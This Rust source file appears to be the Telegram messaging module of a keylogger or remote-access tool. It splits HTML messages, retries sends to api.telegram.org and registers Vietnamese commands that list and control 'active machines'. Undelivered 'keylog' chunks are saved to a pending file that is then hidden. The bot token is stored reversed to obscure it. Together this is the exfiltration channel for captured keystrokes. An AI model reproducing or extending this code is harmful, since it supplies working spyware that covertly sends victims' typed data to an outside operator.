//! Telegram Bot API – sending messages, photos, albums, documents and polling.

use crate::config;
use crate::globals;
use crate::state;
use crate::utils::{self, log_message};
use regex::Regex;
use serde_json::{json, Value};
use std::sync::{Mutex, OnceLock};
use std::time::Duration;

pub fn api(method: &str) -> String {
    format!("https://api.telegram.org/bot{}/{}", config::bot_token(), method)
}

/// Move a split position back so it never lands inside an HTML tag (`<b>`) or an
/// entity (`&amp;`). A cut there makes Telegram reject the chunk with
/// "can't parse entities", which used to make the client resend the message as plain
/// text and show every tag to the user.
fn safe_split_point(text: &str, at: usize) -> usize {
    let mut idx = at;
    if let Some(lt) = text[..idx].rfind('<') {
        if !text[lt..idx].contains('>') && lt > 0 {
            idx = lt;
        }
    }
    if let Some(amp) = text[..idx].rfind('&') {
        let fragment = &text[amp + 1..idx];
        if !fragment.contains(';') && fragment.len() <= 10 && !fragment.contains('<') && amp > 0 {
            idx = amp;
        }
    }
    idx
}

/// Split text into <= chunk_size pieces, closing/reopening HTML tags so that each
/// chunk is independently parseable by Telegram (mirrors `_split_html_chunks`).
pub fn split_html_chunks(text: &str, chunk_size: usize) -> Vec<String> {
    static TAG_RE: OnceLock<Regex> = OnceLock::new();
    let tag_re = TAG_RE.get_or_init(|| Regex::new(r"</?([a-zA-Z][a-zA-Z0-9]*)[^>]*>").unwrap());

    fn open_tags(tag_re: &Regex, fragment: &str) -> Vec<String> {
        let mut stack: Vec<String> = Vec::new();
        for caps in tag_re.captures_iter(fragment) {
            let raw = caps.get(0).map(|m| m.as_str()).unwrap_or("");
            let name = caps
                .get(1)
                .map(|x| x.as_str().to_lowercase())
                .unwrap_or_default();
            if raw.ends_with("/>") || name == "br" {
                continue;
            }
            if raw.starts_with("</") {
                if let Some(pos) = stack.iter().rposition(|t| *t == name) {
                    stack.remove(pos);
                }
            } else {
                stack.push(name);
            }
        }
        stack
    }

    let mut chunks: Vec<String> = Vec::new();
    let mut remaining = text.to_string();
    while !remaining.is_empty() {
        if remaining.len() <= chunk_size {
            chunks.push(remaining);
            break;
        }
        let window = chunk_size.min(remaining.len() - 1);
        let preferred = match remaining[..window].rfind('\n') {
            Some(p) if p > 0 => p,
            _ => window,
        };
        let mut at = preferred;
        while at > 0 && !remaining.is_char_boundary(at) {
            at -= 1;
        }
        if at == 0 {
            at = window;
            while at > 0 && !remaining.is_char_boundary(at) {
                at -= 1;
            }
        }
        // Never cut inside a tag or an entity: that would make the chunk unparseable
        // for Telegram (which then falls back to showing the raw tags as plain text).
        let safe = safe_split_point(&remaining, at);
        let split_at = if safe > 0 { safe } else { at };
        let piece = remaining[..split_at].to_string();
        let unclosed = open_tags(tag_re, &piece);
        let closing: String = unclosed
            .iter()
            .rev()
            .map(|t| format!("</{}>", t))
            .collect::<Vec<_>>()
            .join("");
        let reopening: String = unclosed
            .iter()
            .map(|t| format!("<{}>", t))
            .collect::<Vec<_>>()
            .join("");
        chunks.push(format!("{}{}", piece, closing));
        let rest = remaining[split_at..].trim_start_matches('\n').to_string();
        remaining = format!("{}{}", reopening, rest);
    }
    chunks
}

fn is_ok(r: reqwest::blocking::Response) -> bool {
    if r.status().as_u16() != 200 {
        return false;
    }
    r.text()
        .ok()
        .and_then(|t| serde_json::from_str::<Value>(&t).ok())
        .map(|v| v["ok"].as_bool().unwrap_or(false))
        .unwrap_or(false)
}

/// POST a plain form with up to 3 attempts; falls back to plain text when Telegram
/// complains about HTML entities.
fn post_form_retry(method: &str, params: &[(&str, &str)], timeout_secs: u64) -> bool {
    let url = api(method);
    for attempt in 0..3 {
        match globals::g()
            .http
            .post(&url)
            .timeout(Duration::from_secs(timeout_secs))
            .form(params)
            .send()
        {
            Ok(r) => {
                let status = r.status().as_u16();
                let body = r.text().unwrap_or_default();
                let parsed = serde_json::from_str::<Value>(&body).ok();
                let ok = status == 200
                    && parsed
                        .as_ref()
                        .map(|v| v["ok"].as_bool().unwrap_or(false))
                        .unwrap_or(false);
                if ok {
                    return true;
                }
                if status == 400 && body.contains("can't parse entities") {
                    // Retry as plain text, but strip the tags first: sending the raw
                    // HTML without `parse_mode` would show `<b>` / `<code>` to the user.
                    let plain_text = params
                        .iter()
                        .find(|(k, _)| *k == "text")
                        .map(|(_, v)| utils::html_to_plain(v))
                        .unwrap_or_default();
                    let plain: Vec<(&str, &str)> = params
                        .iter()
                        .filter(|(k, _)| *k != "parse_mode")
                        .map(|(k, v)| {
                            if *k == "text" {
                                (*k, plain_text.as_str())
                            } else {
                                (*k, *v)
                            }
                        })
                        .collect();
                    if let Ok(r2) = globals::g()
                        .http
                        .post(&url)
                        .timeout(Duration::from_secs(timeout_secs))
                        .form(&plain)
                        .send()
                    {
                        if is_ok(r2) {
                            return true;
                        }
                    }
                }
            }
            Err(e) => {
                log_message(&format!("Telegram {} attempt {} error: {}", method, attempt + 1, e));
            }
        }
        std::thread::sleep(Duration::from_secs(1));
    }
    false
}

/// Send a (possibly long) HTML text, splitting into Telegram-sized chunks.
/// Failed chunks are appended to the pending keylog file (`data_0` in the outbox)
/// when `save_on_fail` is set.
pub fn send_telegram_message(
    text: &str,
    save_on_fail: bool,
    reply_markup: Option<&Value>,
    collect_failed: Option<&Mutex<Vec<String>>>,
) -> bool {
    if text.trim().is_empty() {
        return true;
    }
    let machine = state::machine_name();
    // The machine name is user controlled (`/name`), so it must be HTML-escaped –
    // an unescaped `<` would break the entity parsing of the whole message.
    let machine_html = utils::html_escape(&machine);
    let prefix_plain = format!("[{}]", machine);
    let prefix_html = format!("<b>[{}]</b>", machine_html);
    let mut text = text.to_string();
    if !text.contains(&prefix_plain) && !text.contains(&prefix_html) {
        text = format!("{} {}", prefix_html, text);
    }

    let chunks = split_html_chunks(&text, 3800);
    let mut overall_success = true;
    let cid = globals::chat_id();

    for (idx, chunk) in chunks.iter().enumerate() {
        let markup_string = if idx == chunks.len() - 1 {
            reply_markup.map(|m| m.to_string())
        } else {
            None
        };
        let mut params: Vec<(&str, &str)> = vec![
            ("chat_id", cid.as_str()),
            ("text", chunk.as_str()),
            ("parse_mode", "HTML"),
        ];
        if let Some(m) = &markup_string {
            params.push(("reply_markup", m.as_str()));
        }
        let chunk_success = post_form_retry("sendMessage", &params, 10);
        if !chunk_success {
            overall_success = false;
            if let Some(failed) = collect_failed {
                failed.lock().unwrap().push(chunk.clone());
            }
            if save_on_fail {
                append_pending_chunk(chunk);
            }
        }
    }
    overall_success
}

fn append_pending_chunk(chunk: &str) {
    use std::io::Write;
    let pending = utils::keylog_pending_path();
    let _guard = globals::g().outbox_pending_lock.lock().unwrap();
    if let Ok(mut f) = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(&pending)
    {
        if f.write_all(chunk.as_bytes()).is_ok() {
            log_message("Appended failed keylog chunk to the pending keylog file");
            drop(f);
            utils::hide_path(&pending, false);
        }
    }
}

pub fn send_text(text: &str) -> bool {
    send_telegram_message(text, true, None, None)
}

pub fn send_text_markup(text: &str, markup: &Value) -> bool {
    send_telegram_message(text, true, Some(markup), None)
}

pub fn setup_bot_commands() {
    let url = api("setMyCommands");
    let body = json!({
        "commands": [
            {"command": "list", "description": "Liệt kê danh sách các máy đang hoạt động"},
            {"command": "status", "description": "Xem trạng thái và Bảng điều khiển các máy"},
            {"command": "help", "description": "Hướng dẫn sử dụng chi tiết"}
        ]
    });
    let _ = globals::g()
        .http
        .post(&url)
        .timeout(Duration::from_secs(10))
        .json(&body)
        .send();
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn split_html_chunks_keeps_tags_balanced() {
        let text = format!("<b>Tiêu đề</b>\n{}", "<pre>abc</pre>".repeat(40));
        let chunks = split_html_chunks(&text, 100);
        assert!(chunks.len() > 1, "text should have been split");
        for chunk in &chunks {
            assert!(!chunk.is_empty());
            assert_eq!(
                chunk.matches("<b>").count(),
                chunk.matches("</b>").count(),
                "unbalanced <b> in {:?}",
                chunk
            );
            assert_eq!(
                chunk.matches("<pre>").count(),
                chunk.matches("</pre>").count(),
                "unbalanced <pre> in {:?}",
                chunk
            );
            assert!(!chunk.ends_with('<'), "chunk ends inside a tag: {:?}", chunk);
        }
        // Nothing is dropped by the split.
        let joined: String = chunks.join("");
        assert_eq!(joined.matches("abc").count(), 40);
    }

    #[test]
    fn split_html_chunks_never_breaks_entities() {
        let text = "&amp;".repeat(60);
        let chunks = split_html_chunks(&text, 20);
        for chunk in &chunks {
            for (i, _) in chunk.match_indices('&') {
                assert!(
                    chunk[i..].starts_with("&amp;"),
                    "entity cut in half: {:?}",
                    chunk
                );
            }
        }
        let joined: String = chunks.join("");
        assert_eq!(joined.matches("&amp;").count(), 60);
    }

    #[test]
    fn api_url_decodes_the_reversed_token() {
        // config.rs stores the token reversed; the URL must carry the decoded value
        // (id + ':' + secret), otherwise Telegram answers 404 for every call.
        let url = api("getUpdates");
        assert!(url.starts_with("https://api.telegram.org/bot"), "{}", url);
        assert!(url.ends_with("/getUpdates"), "{}", url);
        assert!(url.contains(':'), "token was not decoded: {}", url);
    }

    #[test]
    fn html_to_plain_strips_tags_and_entities() {
        let plain =
            utils::html_to_plain("<b>[PC]</b> Xin <code>chào</code> &lt;bạn&gt; &amp; bạn");
        assert_eq!(plain, "[PC] Xin chào <bạn> & bạn");
    }
}
